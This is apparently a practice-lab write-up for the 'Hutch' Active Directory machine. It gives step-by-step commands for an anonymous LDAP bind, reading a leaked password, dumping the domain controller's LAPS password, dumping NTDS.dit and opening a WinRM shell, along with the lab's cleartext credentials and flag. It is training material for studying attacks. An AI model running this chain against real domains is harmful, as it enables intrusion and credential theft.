# Lab Report - Hutch


# Overview 
---
- **Difficulty**: Intermediate
- **Community Rating**: Hard
- **Platform**: Windows - Active Directory
- **Link**: https://portal.offsec.com/machine/hutch-604/overview/details

## Resolution Summary 
---
Starting without any foothold credentials, we connected to LDAP with anonymous bind and found a password in the description field of the `fmcsorley` domain user. using these new credentials, we abused `ReadLAPSPassword` over the DC computer to retrieve the DC's local administrator user password, allowing us to perform a DCSync and successfully compromise the domain.

# Information Gathering 
---
- Having started without any credentials, we attempted to enumerate domain information with anonymous access. 
- We could perform an anonymous LDAP bind and retrieved a list of domain users, one of which (`fmcsorley`) had a password in their description: 
```bash
nxc ldap 192.168.146.122 -u '' -p '' --users
```
<p align="center">
  <img src="./assets/Screenshots/1.png" />
</p>


- Before proceeding any further, we validated the credentials, and they were correct: 
```bash
nxc smb 192.168.146.122 -u 'fmcsorley' -p 'CrabSharkJellyfish192'
```
<p align="center">
  <img src="./assets/Screenshots/2.png" />
</p>


- We started by collecting bloodhound data in order to find an attack path that we could leverage to further our access in the domain.
```bash
nxc ldap 192.168.146.122 -u 'fmcsorley' -p 'CrabSharkJellyfish192' --bloodhound --collection all --dns-server 192.168.146.122
```
<p align="center">
  <img src="./assets/Screenshots/4.png" />
</p>


- We discovered the following chain, which would allow us to fully compromise the AD domain.
<p align="center">
  <img src="./assets/Screenshots/3.png" />
</p>


- First, we retrieved the (cleartext) LAPS password of the DC:
	- The printed password will be the one of the Administrator user on the DC.
```bash
bloodyad --host 192.168.146.122 -d hutch.offsec -u 'fmcsorley' -p 'CrabSharkJellyfish192' get search --filter '(ms-mcs-admpwdexpirationtime=*)' --attr ms-mcs-admpwd,ms-mcs-admpwdexpirationtime
```
<p align="center">
  <img src="./assets/Screenshots/5.png" />
</p>


- We can confirm domain compromise by validating the credentials and dumping NTDS.dit: 
```bash
nxc smb 192.168.146.122 -u 'administrator' -p 'WFMX[I5$iCG#.[' --ntds
```
<p align="center">
  <img src="./assets/Screenshots/6.png" />
</p>


- Finally, we gained a shell session over WinRM as `Administartor` and retrieved the flag: 
```bash
evil-winrm -i 192.168.146.122 -u Administrator -p 'WFMX[I5$iCG#.['
cat C:\Users\Administrator\Desktop\proof.txt; whoami; ipconfig
```
<p align="center">
  <img src="./assets/Screenshots/7.png" />
</p>


# Trophy 
---
**Proof.txt → `d77de0e3ef1179cba6769e54a628c63a`**

# Lessons Learned
---
- The LAPS password on a computer corresponds to the password of the local administrator user on that computer.
	- It is not the password of the computer account.
